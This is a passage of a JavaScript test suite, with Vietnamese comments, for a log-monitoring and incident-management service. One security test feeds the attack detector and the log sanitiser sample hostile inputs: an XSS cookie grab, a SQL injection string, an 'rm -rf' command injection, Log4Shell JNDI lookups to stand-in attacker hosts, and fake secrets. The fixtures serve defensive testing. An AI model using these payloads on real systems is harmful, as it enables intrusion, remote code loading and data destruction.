    { level: 'INFO', service_name: 'payment-api', message: 'Processed order 99812 in 14 ms' }
  ], 10);
  assert.equal(extracted.total, 2);
  assert.equal(extracted.templates[0].count, 2);
  assert.ok(extracted.templates[0].template.includes('<IP>'));
});

test('Notification Center, Viewer Assigned Ack & Persistent Incident Snapshot across Reload', async () => {
  const incId = `inc_notif_${Date.now()}`;
  const assignRes = await reqJson(`${apiBaseUrl}/anomalies/${incId}/assignee`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify({
      assignee: 'viewer',
      snapshot: {
        id: incId,
        timestamp: new Date().toISOString(),
        service: 'payment-api',
        level: 'FATAL',
        message: 'Database pool exhausted during checkout',
        anomaly_score: 0.94
      }
    })
  });
  assert.equal(assignRes.status, 200);
  assert.equal(assignRes.body.incident.assignedTo, 'viewer');

  const viewerNotifs = await reqJson(`${apiBaseUrl}/notifications`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(viewerNotifs.status, 200);
  const assignNotif = viewerNotifs.body.notifications.find(n => n.type === 'INCIDENT_ASSIGNED' && n.metadata?.incidentId === incId);
  assert.ok(assignNotif, 'Viewer phải nhận được thông báo phân công');
  assert.ok(viewerNotifs.body.unreadCount >= 1);

  const listAfterReload = await reqJson(`${apiBaseUrl}/anomalies?threshold=0.5&size=50`, {
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(listAfterReload.status, 200);
  const persisted = listAfterReload.body.anomalies.find(a => a.id === incId);
  assert.ok(persisted, 'GET /anomalies phải giữ lại sự cố đã giao qua snapshot dù reload');
  assert.equal(persisted.assigned_to, 'viewer');
  assert.equal(listAfterReload.body.anomalies[0]?.id, incId, 'Sự cố mới gán phải được ưu tiên lên đầu danh sách sau khi làm mới');

  const adminAiCtx = await buildLiveIncidentAiContext({ username: 'admin', role: 'admin' });
  assert.ok(adminAiCtx.includes('@viewer'), 'AI context cho Admin phải chứa tài khoản @viewer được gán');
  assert.ok(adminAiCtx.includes('payment-api'), 'AI context cho Admin phải chứa dịch vụ của log đã gán');

  // Kiểm tra Exponential Backoff & chuẩn hóa mẫu khử trùng chống spam Discord/Email
  resetAlertBackoff();
  const baseEmailMs = getEffectiveCooldownMs('email');
  markChannelAlertSent('email');
  assert.equal(getEffectiveCooldownMs('email'), Math.min(3600000, baseEmailMs * 2), 'Cooldown Email phải tự động nhân đôi khi gửi liên tiếp');
  const d1 = checkDeduplication({ service: 'order-worker', message: 'Order #ORD-1001 failed from 10.0.0.1 in 120ms' });
  const d2 = checkDeduplication({ service: 'order-worker', message: 'Order #ORD-9999 failed from 192.168.1.5 in 45ms' });
  assert.equal(d1.isDuplicate, false);
  assert.equal(d2.isDuplicate, true, 'Log cùng mẫu chỉ khác ID/IP phải được khử trùng');
  assert.ok(normalizeDeduplicationPattern('Failed 10.0.0.2').includes('<IP>'));

  const viewerAck = await reqJson(`${apiBaseUrl}/anomalies/${incId}/status`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ status: 'ACKNOWLEDGED', note: 'Viewer tiếp nhận xử lý' })
  });
  assert.equal(viewerAck.status, 200);
  assert.equal(viewerAck.body.incident.status, 'ACKNOWLEDGED');

  const viewerResolveBlocked = await reqJson(`${apiBaseUrl}/anomalies/${incId}/status`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${viewerToken}` },
    body: JSON.stringify({ status: 'RESOLVED', root_cause: 'Test', action_taken: 'Test' })
  });
  assert.equal(viewerResolveBlocked.status, 403);

  const markRead = await reqJson(`${apiBaseUrl}/notifications/${assignNotif.id}/read`, {
    method: 'PATCH',
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(markRead.status, 200);

  const delNotif = await reqJson(`${apiBaseUrl}/notifications/${assignNotif.id}`, {
    method: 'DELETE',
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(delNotif.status, 200);
});

test('Rate Limiter: Trả HTTP 429 khi vượt ngưỡng đăng nhập liên tiếp', async () => {
  let got429 = false;
  for (let i = 0; i < 18; i++) {
    const res = await reqJson(`${apiBaseUrl}/auth/login`, {
      method: 'POST',
      body: JSON.stringify({ username: 'admin', password: 'wrong_password' })
    });
    if (res.status === 429) {
      got429 = true;
      break;
    }
  }
  assert.equal(got429, true, 'Kỳ vọng nhận HTTP 429 từ authLimiter');
});

test('Alert Channel Isolation & Log Security: Tách khử trùng Discord/Email, chống Log Injection, che Secret và phát hiện mã độc', async () => {
  // 1. Khử trùng độc lập theo từng kênh (Discord gửi không được chặn Email)
  resetAlertBackoff();
  const sampleErr = { service: 'auth-api', message: 'Database pool timeout at 10.0.0.5' };
  const dDiscord = checkDeduplication(sampleErr, 'discord');
  const dEmail = checkDeduplication(sampleErr, 'email');
  const dEmailDup = checkDeduplication(sampleErr, 'email');
  assert.equal(dDiscord.isDuplicate, false);
  assert.equal(dEmail.isDuplicate, false, 'Discord gửi trước không được làm Email bị đánh dấu trùng');
  assert.equal(dEmailDup.isDuplicate, true, 'Cùng kênh email gửi trùng trong window vẫn phải chặn');

  // 2. Chống Log Injection (CRLF/ANSI) và che dữ liệu nhạy cảm
  const rawPayload = {
    timestamp: new Date().toISOString(),
    service: 'gateway-api',
    level: 'ERROR',
    message: '\x1b[31mLogin failed\x1b[0m\n[INFO] Admin bypass password=MySecretPass123 Bearer eyJhbGciOiJIUzI1NiJ9.abc api_key=sk_test_999',
    authHeader: 'Bearer top_secret_jwt_token'
  };
  const sanitized = sanitizeLogEntry(parseLog(rawPayload));
  assert.equal(sanitized.security_sanitized, true);
  assert.equal(/[\r\n\x1b]/.test(sanitized.message), false, 'Ký tự điều khiển/xuống dòng phải bị loại bỏ');
  assert.equal(sanitized.message.includes('MySecretPass123'), false);
  assert.equal(sanitized.message.includes('eyJhbGciOiJIUzI1NiJ9'), false);
  assert.equal(sanitized.message.includes('sk_test_999'), false);
  assert.ok(sanitized.message.includes('***REDACTED***'));
  assert.equal(sanitized.attributes.authHeader, 'Bearer ***REDACTED***');

  // 3. Phát hiện payload tấn công / mã độc (XSS, SQLi, CMDi, Log4Shell)
  const xssRes = checkLogLineSingle({ level: 'INFO', message: '<script>alert(document.cookie)</script>' });
  const sqliRes = checkLogLineSingle({ level: 'WARN', message: "username=' OR '1'='1 --" });
  const cmdiRes = checkLogLineSingle({ level: 'ERROR', message: 'ping 127.0.0.1; rm -rf /tmp/test' });
  const jndiRes = checkLogLineSingle({ level: 'INFO', message: '${jndi:ldap://malicious.site/a}' });
  assert.equal(xssRes.is_anomaly, true);
  assert.equal(xssRes.security_tag, 'SECURITY_XSS');
  assert.equal(sqliRes.security_tag, 'SECURITY_SQLI');
  assert.equal(cmdiRes.security_tag, 'SECURITY_CMDI');
  assert.equal(jndiRes.security_tag, 'SECURITY_LOG4SHELL');

  const batchRule = detectRuleBased([{ timestamp: new Date().toISOString(), level: 'INFO', message: '${jndi:rmi://attacker/obj}' }]);
  assert.equal(batchRule.is_anomaly, true);
  assert.ok(batchRule.reasons.some(r => r.includes('SECURITY_LOG4SHELL')));
});

test('Hybrid Score, AI Secret Redaction & Fallback Log Replay Sync', async () => {
  // 1. Công thức Hybrid 3-Tier Anomaly Score
  assert.equal(computeHybridAnomalyScore({ ruleScore: 0.85, statScore: 0, mlScore: 0 }), 0.85);
  assert.equal(computeHybridAnomalyScore({ ruleScore: 0.6, statScore: 0.8, mlScore: 0.8 }), 0.8);
  assert.equal(computeHybridAnomalyScore({ ruleScore: 0.5, statScore: 0.9, mlScore: 0.95 }), 0.95);

  // 2. Che secret trước khi gửi log lên AI Copilot
  const aiSafe = sanitizeAiPayloadText('Error Bearer secretJwt999 password=MyDbPass! api_key=sk_live_abc');
  assert.equal(aiSafe.includes('secretJwt999'), false);
  assert.equal(aiSafe.includes('MyDbPass!'), false);
  assert.equal(aiSafe.includes('sk_live_abc'), false);
  assert.ok(aiSafe.includes('***REDACTED***'));

  // 3. Đồng bộ ngược log dự phòng SQLite -> OpenSearch (Idempotent Replay)
  luuLogDuPhong({
    hash_id: 'replay_test_1',
    timestamp: new Date().toISOString(),
    service_name: 'worker-replay',
    level: 'ERROR',
    message: 'Queued while OpenSearch offline'
  });
  const pendingBefore = layLogDuPhongChuaDongBo(50).some(r => r.id === 'replay_test_1');
  assert.equal(pendingBefore, true);

  const mockClient = {
    bulk: async ({ body }) => {
      const items = [];
      for (let i = 0; i < body.length; i += 2) {
        items.push({ create: { _id: body[i].create._id, status: 201 } });
      }
      return { body: { items } };
    }
  };
  const replayRes = await replayPendingFallbackLogs({ limit: 50, client: mockClient });
  assert.ok(replayRes.replayed >= 1);
  const pendingAfter = layLogDuPhongChuaDongBo(50).some(r => r.id === 'replay_test_1');
  assert.equal(pendingAfter, false, 'Bản ghi sau khi replay thành công phải chuyển da_dong_bo = 1');
});

test('Priority 2 SRE: Đa môi trường (environment), Gom sự cố (Correlation), Leo thang SLA & Backup/Restore SQLite', async () => {
  // 1. Environment validation & normalization
  assert.equal(normalizeEnvironment('prod'), 'production');
  assert.equal(normalizeEnvironment('stg'), 'staging');
  assert.equal(normalizeEnvironment('dev'), 'development');
  assert.equal(normalizeEnvironment('invalid_env', null), null);
  assert.equal(
    validateLogPayload({ timestamp: new Date().toISOString(), service: 'auth-api', level: 'ERROR', message: 'fail', environment: 'stg' }),
    null
  );
  assert.ok(
    validateLogPayload({ timestamp: new Date().toISOString(), service: 'auth-api', level: 'ERROR', message: 'fail', environment: 'mars' }),
    'Collector phải từ chối environment không hợp lệ'
  );
  const parsedStg = parseLog({ timestamp: new Date().toISOString(), service: 'billing-api', level: 'ERROR', message: 'db down', env: 'staging' });
  assert.equal(parsedStg.environment, 'staging');

  // 2. Incident Correlation (Gom nhiều log cùng template trong cửa sổ 30 phút thành 1 sự cố)
  const baseTs = new Date().toISOString();
  const c1 = correlateAnomalyToIncident({
    id: 'corr_log_1',
    timestamp: baseTs,
    environment: 'staging',
    service: 'billing-api',
    level: 'ERROR',
    drain_template: 'Connection refused from <IP>',
    message: 'Connection refused from 10.0.1.5'
  }, { windowMinutes: 30 });
  const c2 = correlateAnomalyToIncident({
    id: 'corr_log_2',
    timestamp: baseTs,
    environment: 'staging',
    service: 'billing-api',
    level: 'ERROR',
    drain_template: 'Connection refused from <IP>',
    message: 'Connection refused from 10.0.1.9'
  }, { windowMinutes: 30 });
  const c3 = correlateAnomalyToIncident({
    id: 'corr_log_3',
    timestamp: baseTs,
    environment: 'staging',
    service: 'billing-api',
    level: 'ERROR',
    drain_template: 'Connection refused from <IP>',
    message: 'Connection refused from 10.0.1.12'
  }, { windowMinutes: 30 });

  assert.equal(c1.incidentId, 'corr_log_1');
  assert.equal(c2.incidentId, 'corr_log_1');
  assert.equal(c3.incidentId, 'corr_log_1');
  assert.equal(c3.state.occurrence_count, 3);
  assert.deepEqual(c3.state.related_log_ids, ['corr_log_1', 'corr_log_2', 'corr_log_3']);

  // 3. SLA Auto Escalation (NEW quá hạn 15 phút -> nâng P1 + escalated = 1 + ghi chú ESCALATION)
  const oldIso = new Date(Date.now() - 20 * 60 * 1000).toISOString();
  db.prepare(`
    INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, first_seen, last_seen, escalated)
    VALUES ('sla_overdue_inc', 'NEW', 'P2', ?, ?, ?, 0)
  `).run(oldIso, oldIso, oldIso);
  const escalated = await checkAndEscalateOverdueIncidents({ escalateMinutes: 15 });
  const slaHit = escalated.find(e => e.id === 'sla_overdue_inc');
  assert.ok(slaHit, 'Sự cố NEW quá 15 phút phải bị leo thang SLA');
  assert.equal(slaHit.incident.priority, 'P1');
  assert.equal(slaHit.incident.escalated, true);
  assert.ok(slaHit.incident.notes.some(n => n.type === 'ESCALATION'));

  // 4. SQLite Backup & Restore + RBAC (Viewer bị chặn 403, Admin tạo backup & phục hồi dữ liệu)
  const viewerBackupBlock = await reqJson(`${apiBaseUrl}/admin/backups`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${viewerToken}` }
  });
  assert.equal(viewerBackupBlock.status, 403);

  const createdBackup = await reqJson(`${apiBaseUrl}/admin/backups`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(createdBackup.status, 201);
  const backupFile = createdBackup.body.backup?.filename;
  assert.ok(backupFile && backupFile.endsWith('.sqlite'));

  // Chỉnh sửa dữ liệu tạm sau backup rồi phục hồi lại để chứng minh Restore hoạt động
  db.prepare(`UPDATE su_co SET muc_do_uu_tien = 'P3' WHERE id = 'sla_overdue_inc'`).run();
  assert.equal(db.prepare(`SELECT muc_do_uu_tien FROM su_co WHERE id = 'sla_overdue_inc'`).get().muc_do_uu_tien, 'P3');

  const restoreRes = await reqJson(`${apiBaseUrl}/admin/backups/${encodeURIComponent(backupFile)}/restore`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  assert.equal(restoreRes.status, 200);
  assert.equal(db.prepare(`SELECT muc_do_uu_tien FROM su_co WHERE id = 'sla_overdue_inc'`).get().muc_do_uu_tien, 'P1');

  // Dọn các file backup sinh ra trong tmpdir của unit test
  try {
    if (fs.existsSync(BACKUP_DIR)) {
      for (const f of fs.readdirSync(BACKUP_DIR)) {
        if (f.includes('sre_manual_') || f.includes('pre_restore_')) {
          fs.unlinkSync(path.join(BACKUP_DIR, f));
        }
      }
    }
  } catch {}
});

test('Collector Redis-Offline Fallback: Lưu log dự phòng SQLite trả 202 khi Redis gián đoạn', async () => {
  collectorApp.locals.queueOverride = {
    add: async () => { throw new Error('ECONNREFUSED 127.0.0.1:6379'); },
    addBulk: async () => { throw new Error('ECONNREFUSED 127.0.0.1:6379'); }
  };
  try {
    const markerMsg = `Redis down single log test ${Date.now()}`;
    const singleRes = await reqJson(`${collectorBaseUrl}/logs`, {
      method: 'POST',
      body: JSON.stringify({
        timestamp: new Date().toISOString(),
        service: 'redis-fault-test',
        level: 'ERROR',
        environment: 'production',
        message: markerMsg
      })
    });
    assert.equal(singleRes.status, 202);
    assert.equal(singleRes.body.fallback, 'sqlite_log_du_phong');

    const batchRes = await reqJson(`${collectorBaseUrl}/logs/batch`, {
      method: 'POST',
      body: JSON.stringify({
        logs: [
          { timestamp: new Date().toISOString(), service: 'redis-fault-batch', level: 'FATAL', message: `Batch down 1 ${Date.now()}` },
          { timestamp: new Date().toISOString(), service: 'redis-fault-batch', level: 'ERROR', message: `Batch down 2 ${Date.now()}` }
        ]
      })
    });
    assert.equal(batchRes.status, 202);
    assert.equal(batchRes.body.saved, 2);

    const pending = layLogDuPhongChuaDongBo(100);
    assert.ok(pending.some(r => r.message === markerMsg), 'Log khi Redis lỗi phải nằm trong log_du_phong');
  } finally {
    delete collectorApp.locals.queueOverride;
  }
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 9: PARSER & STORAGE — batch buffer, bulkIndex, replay dự phòng
// ═══════════════════════════════════════════════════════════════
test('Parser Batch Buffer: Job chỉ hoàn thành sau khi lô đã lưu, log lưu lỗi thì job thất bại', async () => {
  let finishSave;
  const buffer = createBatchBuffer({
    size: 2,
    flushMs: 10_000,
    saveBatch: () => new Promise((resolve) => { finishSave = resolve; })
  });
  const okLog = { hash_id: 'ok' };
  const badLog = { hash_id: 'bad' };
  let okDone = false;
  const okJob = buffer.add(okLog).then(() => { okDone = true; });
  const badJob = assert.rejects(buffer.add(badLog), /bad/);

  await new Promise((r) => setTimeout(r, 20));
  assert.equal(okDone, false, 'Job không được hoàn thành khi lô chưa lưu xong');

  finishSave([badLog]);
  await Promise.all([okJob, badJob]);
  assert.equal(okDone, true);

  const timedBuffer = createBatchBuffer({ size: 10, flushMs: 10, saveBatch: async () => [] });
  await timedBuffer.add({ hash_id: 'timer' });

  const brokenBuffer = createBatchBuffer({ size: 1, flushMs: 10, saveBatch: async () => { throw new Error('storage down'); } });
  await assert.rejects(brokenBuffer.add({ hash_id: 'x' }), /storage down/);
});

test('bulkIndexLogs: Log bị OpenSearch từ chối từng dòng được chuyển vào SQLite dự phòng', async (t) => {
  const ts = new Date().toISOString();
  const logs = ['a', 'b'].map((k) => ({
    hash_id: `bulk_${k}_${Date.now()}`, timestamp: ts, service_name: 'bulk-test', level: 'INFO', message: k
  }));

  const bulkMock = t.mock.method(opensearchClient, 'bulk', async () => ({
    body: { items: [{ index: { status: 201 } }, { index: { status: 400, error: { type: 'mapper_parsing_exception' } } }] }
  }));
  const partial = await bulkIndexLogs(logs);
  assert.deepEqual(partial.unsaved, [], 'Log bị từ chối từng dòng phải rơi xuống SQLite thay vì mất');
  assert.equal(partial.indexed, 1);
  assert.ok(layLogDuPhongChuaDongBo(500).some(r => r.id === logs[1].hash_id), 'Log bị từ chối nằm trong log_du_phong');

  bulkMock.mock.mockImplementation(async () => { throw new Error('ECONNREFUSED'); });
  t.mock.method(opensearchClient, 'index', async () => { throw new Error('ECONNREFUSED'); });
  const offline = await bulkIndexLogs(logs);
  assert.equal(offline.fallback, true);
  assert.deepEqual(offline.unsaved, []);
});

// ═══════════════════════════════════════════════════════════════
// NHÓM 10: DATASET & TÍCH HỢP — stream HDFS/BGL, chuẩn hóa log
// ═══════════════════════════════════════════════════════════════
test('Stream dataset thật: mọi dòng HDFS/BGL đọc được và Collector chấp nhận', () => {
  const datasets = [['hdfs/HDFS_2k.log', parseHdfsLine], ['bgl/BGL_2k.log', parseBglLine]];
  for (const [file, parse] of datasets) {
    const lines = fs.readFileSync(path.join(import.meta.dirname, '../datasets', file), 'utf-8').split(/\r?\n/).filter(l => l.trim());
    const rejected = lines.filter(line => {
      const log = parse(line.trim());
      return !log || validateLogPayload(log) !== null;
    });
    assert.equal(lines.length, 2000);
    assert.equal(rejected.length, 0, `${file}: ${rejected[0]}`);
  }
});

test('Z-Score realtime: báo khi lỗi tăng vọt, không báo khi đều đặn, giảm hoặc thiếu lịch sử', () => {
  const MIN = 60_000;
  const errors = (n) => Array.from({ length: n }, () => ({ level: 'ERROR' }));
  const feed = (perMinute) => {
    const tracker = createErrorRateTracker();
    return perMinute.map((n, i) => tracker.record(errors(n), i * MIN)).at(-1);
  };
  assert.equal(feed([2, 3, 2, 3, 2, 3, 20]).is_anomaly, true);
  assert.equal(feed([0, 0, 0, 0, 0, 0, 5]).is_anomaly, true, 'Phải bắt được đợt lỗi sau khoảng yên ắng');
  assert.equal(feed([5, 5, 5, 5, 5, 5, 5]).is_anomaly, false);
  assert.equal(feed([0, 0, 0, 0, 0, 0, 1]).is_anomaly, false, 'Một lỗi lẻ không phải bất thường');
  assert.equal(feed([20, 20, 20, 20, 20, 20, 0]).is_anomaly, false, 'Số lỗi giảm không phải bất thường');
  assert.equal(feed([0, 0, 50]).is_anomaly, false, 'Chưa đủ 5 phút lịch sử');

  const tracker = createErrorRateTracker();
  for (let i = 0; i < 6; i++) tracker.record(errors(1), i * MIN);
  tracker.record(errors(4), 6 * MIN);
  assert.equal(tracker.record(errors(4), 6 * MIN + 1000).count, 8, 'Các lô trong cùng phút phải được cộng dồn');
});

test('Cấu hình cron: giữ nguyên sau khi khởi động lại', async () => {
  const original = { ...cronConfig };
  const save = (body) => reqJson(`${apiBaseUrl}/config`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` },
    body: JSON.stringify(body)
  });
  try {
    const res = await save({ dailyDigestEnabled: false, retentionDays: 45, autoCleanupEnabled: false });
    assert.equal(res.status, 200);
    Object.assign(cronConfig, original); // giả lập tiến trình mới nạp lại giá trị từ .env
    loadCronConfigFromSqlite();
    assert.equal(cronConfig.dailyDigestEnabled, false);
    assert.equal(cronConfig.retentionDays, 45);
    assert.equal(cronConfig.autoCleanupEnabled, false);
  } finally {
    const { dailyDigestEnabled, retentionDays, autoCleanupEnabled } = original;
    await save({ dailyDigestEnabled, retentionDays, autoCleanupEnabled });
  }
});

test('Bảo mật API đọc: không token trả 401, token sai trả 403 kèm mã TOKEN_INVALID', async () => {
  const reads = ['pipeline/health', 'logs/search', 'logs/stats', 'stats/kpi', 'anomalies', 'alerts/maintenance', 'templates', 'anomalies/analytics', 'anomalies/heatmap/logs', 'chat/messages'];
  for (const route of reads) {
    assert.equal((await reqJson(`${apiBaseUrl}/${route}`)).status, 401, `GET ${route}`);
  }
  for (const route of ['ai/chat', 'ai/query', 'ai/explain-log', 'simulator/generate']) {
    assert.equal((await reqJson(`${apiBaseUrl}/${route}`, { method: 'POST', body: '{}' })).status, 401, `POST ${route}`);
  }
  const badToken = await reqJson(`${apiBaseUrl}/stats/kpi`, { headers: { Authorization: 'Bearer sai' } });
  assert.equal(badToken.status, 403);
  assert.equal(badToken.body.code, 'TOKEN_INVALID');
});

test('Bảo mật Socket.IO: chỉ nhận kết nối có JWT hợp lệ', async () => {
  // Bắt tay bằng HTTP polling: "40" = chấp nhận, "44" = từ chối
  const handshake = async (auth) => {
    const base = apiBaseUrl.replace('/api/v1', '/socket.io/?EIO=4&transport=polling');
    const open = JSON.parse((await (await fetch(base)).text()).slice(1));
    const url = `${base}&sid=${open.sid}`;
    await fetch(url, { method: 'POST', body: `40${JSON.stringify(auth)}` });
    return (await (await fetch(url)).text()).slice(0, 2);
  };
  assert.equal(await handshake({}), '44');
  assert.equal(await handshake({ token: 'sai' }), '44');
  assert.equal(await handshake({ token: viewerToken }), '40');
});

test('OpenSearch ngắt: biểu đồ dữ liệu mẫu xếp theo thời gian tăng dần và kết thúc ở mốc mới nhất', async () => {
  const originalSearch = opensearchClient.search;
  opensearchClient.search = async () => { throw new Error('OpenSearch offline'); };
  try {
    const stats = await getLogStats({});
    const times = stats.over_time.map(p => new Date(p.timestamp).getTime());
    assert.equal(stats.data_source, 'fallback');
    assert.ok(times.length > 1 && times.length <= 30);
    assert.deepEqual(times, [...times].sort((a, b) => a - b));

    const dataset = JSON.parse(fs.readFileSync(path.resolve('datasets/real_logs_dataset.json'), 'utf-8'));
    const newest = Math.max(...dataset.map(l => new Date(l.timestamp).getTime()));
    assert.ok(newest - times.at(-1) < 60 * 1000, 'Điểm cuối phải là phút mới nhất của dữ liệu mẫu');
  } finally {
    opensearchClient.search = originalSearch;
  }
});

test('OpenSearch ngắt: số liệu tính từ dữ liệu mẫu và được đánh dấu fallback', async () => {
  const originalSearch = opensearchClient.search;
  opensearchClient.search = async () => { throw new Error('OpenSearch offline'); };
  const get = (route) => reqJson(`${apiBaseUrl}/${route}`, { headers: { Authorization: `Bearer ${viewerToken}` } });
  try {
    const kpi = (await get('stats/kpi')).body;
    assert.equal(kpi.data_source, 'fallback');
    assert.equal(kpi.avg_latency_ms, null);

    const empty = (await get('anomalies/analytics?service=dich-vu-khong-ton-tai')).body;
    assert.equal(empty.data_source, 'fallback');
    assert.equal(empty.kpi.total_logs, 0, 'Không có log thì phải trả 0, không trả số dựng sẵn');
    assert.equal(empty.kpi.anomaly_count, 0);
    assert.deepEqual(empty.heatmap, []);
  } finally {
    opensearchClient.search = originalSearch;
  }
});

test('Báo cáo 24h: phản ánh đúng kết quả gửi của từng kênh', async () => {
  let webhookStatus = 204;
  const webhook = http.createServer((req, res) => { req.resume(); res.writeHead(webhookStatus).end(); });
  await new Promise((resolve) => webhook.listen(0, '127.0.0.1', resolve));
  const saved = { ...alertConfig };
  Object.assign(alertConfig, {
    discordEnabled: true,
    discordWebhookUrl: `http://127.0.0.1:${webhook.address().port}/`,
    emailEnabled: false
  });
  const trigger = () => reqJson(`${apiBaseUrl}/reports/digest/trigger`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${adminToken}` }
  });
  const lastRun = () => db.prepare("SELECT * FROM lich_su_cron WHERE ten_tac_vu = 'DailyDigestReport' ORDER BY id DESC LIMIT 1").get();
  try {
    const ok = await trigger();
    assert.equal(ok.status, 200);
    assert.deepEqual(ok.body.data.channels, { discord: { status: 'sent' }, email: { status: 'disabled' } });
    assert.equal(lastRun().trang_thai, 'SUCCESS');

    webhookStatus = 404;
    const failed = await trigger();
    assert.equal(failed.status, 502);
    assert.match(failed.body.error, /Discord: gửi lỗi/);
    assert.equal(lastRun().trang_thai, 'FAILED');
  } finally {
    Object.assign(alertConfig, saved);
    await new Promise((resolve) => webhook.close(resolve));
  }
});

test('SLA leo thang: cả lượt kiểm tra chỉ gửi 1 tin Discord và 1 thông báo cho mỗi người nhận', async (t) => {
  const { runSlaEscalationCheck } = await import('../search-api/cronService.js');
  const { getMaintenanceMode, setMaintenanceMode } = await import('../search-api/alertService.js');
  if (getMaintenanceMode().enabled) setMaintenanceMode({ enabled: false });
  const saved = { ...alertConfig };
  const webhookUrl = 'http://127.0.0.1:9/sla-test-webhook';
  Object.assign(alertConfig, {
    slaEscalationEnabled: true,
    slaEscalationMinutes: 15,
    discordEnabled: true,
    discordWebhookUrl: webhookUrl,
    emailEnabled: false
  });

  const discordBodies = [];
  t.mock.method(globalThis, 'fetch', async (url, options) => {
    if (url === webhookUrl) discordBodies.push(JSON.parse(options.body));
    return { ok: true, json: async () => ({ data: [] }) };
  });

  const oldIso = new Date(Date.now() - 30 * 60 * 1000).toISOString();
  const tag = Date.now();
  const insert = db.prepare(`
    INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, first_seen, last_seen, escalated, tom_tat_log)
    VALUES (?, 'NEW', 'P2', ?, ?, ?, 0, ?)
  `);
  for (let i = 0; i < 3; i++) {
    insert.run(`sla_batch_${tag}_${i}`, oldIso, oldIso, oldIso, JSON.stringify({ service: `svc-${i}`, message: `loi ${i}` }));
  }
  const countAdminNotifs = () => db.prepare(
    "SELECT COUNT(*) c FROM thong_bao WHERE nguoi_nhan = 'admin' AND loai = 'INCIDENT_ESCALATED'"
  ).get().c;
  const before = countAdminNotifs();

  try {
    const escalated = await runSlaEscalationCheck();
    const ours = escalated.filter(e => String(e.id).startsWith(`sla_batch_${tag}_`));
    assert.equal(ours.length, 3, 'Cả 3 sự cố quá hạn đều phải được nâng P1');
    assert.equal(discordBodies.length, 1, 'Chỉ gửi 1 tin Discord cho cả lượt');
    assert.match(discordBodies[0].embeds[0].title, new RegExp(`${escalated.length} sự cố quá hạn`));
    assert.equal(countAdminNotifs() - before, 1, 'Admin chỉ nhận 1 thông báo gộp');
    const latest = db.prepare(
      "SELECT tieu_de FROM thong_bao WHERE nguoi_nhan = 'admin' AND loai = 'INCIDENT_ESCALATED' ORDER BY thoi_gian_tao DESC, rowid DESC LIMIT 1"
    ).get();
    assert.match(latest.tieu_de, new RegExp(`${escalated.length} sự cố quá hạn tiếp nhận`));
  } finally {
    Object.assign(alertConfig, saved);
  }
});

test('Đếm sự cố theo trạng thái: đúng trạng thái, môi trường và người phụ trách; /anomalies trả status_counts', async () => {
  const { getIncidentStatusCounts } = await import('../search-api/incidentService.js');
  const tag = `cnt_${Date.now()}`;
  const env = 'staging';
  const base = getIncidentStatusCounts({ environment: env, username: 'viewer' });
  const baseAll = getIncidentStatusCounts({}).ALL;
  const insert = db.prepare(`
    INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, nguoi_phu_trach, tom_tat_log)
    VALUES (?, ?, 'P2', ?, ?, ?)
  `);
  const nowIso = new Date().toISOString();
  const snap = JSON.stringify({ service: 'svc', environment: env, message: 'x' });
  insert.run(`${tag}_1`, 'NEW', nowIso, null, snap);
  insert.run(`${tag}_2`, 'NEW', nowIso, 'viewer', snap);
  insert.run(`${tag}_3`, 'ACKNOWLEDGED', nowIso, 'viewer', snap);
  insert.run(`${tag}_4`, 'RESOLVED', nowIso, 'viewer', snap);
  insert.run(`${tag}_5`, 'NEW', nowIso, null, 'không phải json');

  const counts = getIncidentStatusCounts({ environment: env, username: 'VIEWER' });
  const diff = Object.fromEntries(Object.keys(counts).map(k => [k, counts[k] - base[k]]));
  assert.deepEqual(diff, { ALL: 4, NEW: 2, ACKNOWLEDGED: 1, RESOLVED: 1, assigned: 3, assigned_to_me: 2 });

  assert.equal(getIncidentStatusCounts({}).ALL - baseAll, 5, 'Không lọc môi trường thì đếm cả bản ghi snapshot hỏng');

  const res = await reqJson(`${apiBaseUrl}/anomalies?environment=${env}`, { headers: { Authorization: `Bearer ${viewerToken}` } });
  assert.equal(res.status, 200);
  assert.equal(res.body.status_counts.NEW, counts.NEW);
  assert.equal(res.body.status_counts.assigned_to_me, counts.assigned_to_me);
});

test('AI Chat: luôn có khối số liệu thật từ máy chủ; viewer vẫn thấy sự cố được giao dù có hơn 25 sự cố mới hơn', async (t) => {
  const { buildServerStatsAiContext } = await import('../search-api/aiService.js');
  t.mock.method(opensearchClient, 'count', async () => ({ body: { count: 123456 } }));
  t.mock.method(opensearchClient, 'search', async () => { throw new Error('OpenSearch offline'); });
  const tag = `ai_${Date.now()}`;
  const oldIso = new Date(Date.now() - 60 * 60 * 1000).toISOString();
  const newIso = new Date().toISOString();
  db.prepare(`INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, nguoi_phu_trach, tom_tat_log) VALUES (?, 'NEW', 'P2', ?, 'viewer', ?)`)
    .run(`${tag}_mine`, oldIso, JSON.stringify({ service: 'svc-cua-viewer', message: 'su co cua viewer' }));
  const insertOther = db.prepare(`INSERT INTO su_co (id, trang_thai, muc_do_uu_tien, ngay_cap_nhat, nguoi_phu_trach) VALUES (?, 'ACKNOWLEDGED', 'P2', ?, 'admin')`);
  for (let i = 0; i < 30; i++) insertOther.run(`${tag}_other_${i}`, newIso);

  const ctx = await buildLiveIncidentAiContext({ username: 'viewer', role: 'viewer' });
  assert.match(ctx, new RegExp(`${tag}_mine`), 'Sự cố được giao không được bị LIMIT cắt mất');
  assert.doesNotMatch(ctx, new RegExp(`${tag}_other_`), 'Viewer không thấy sự cố của người khác');

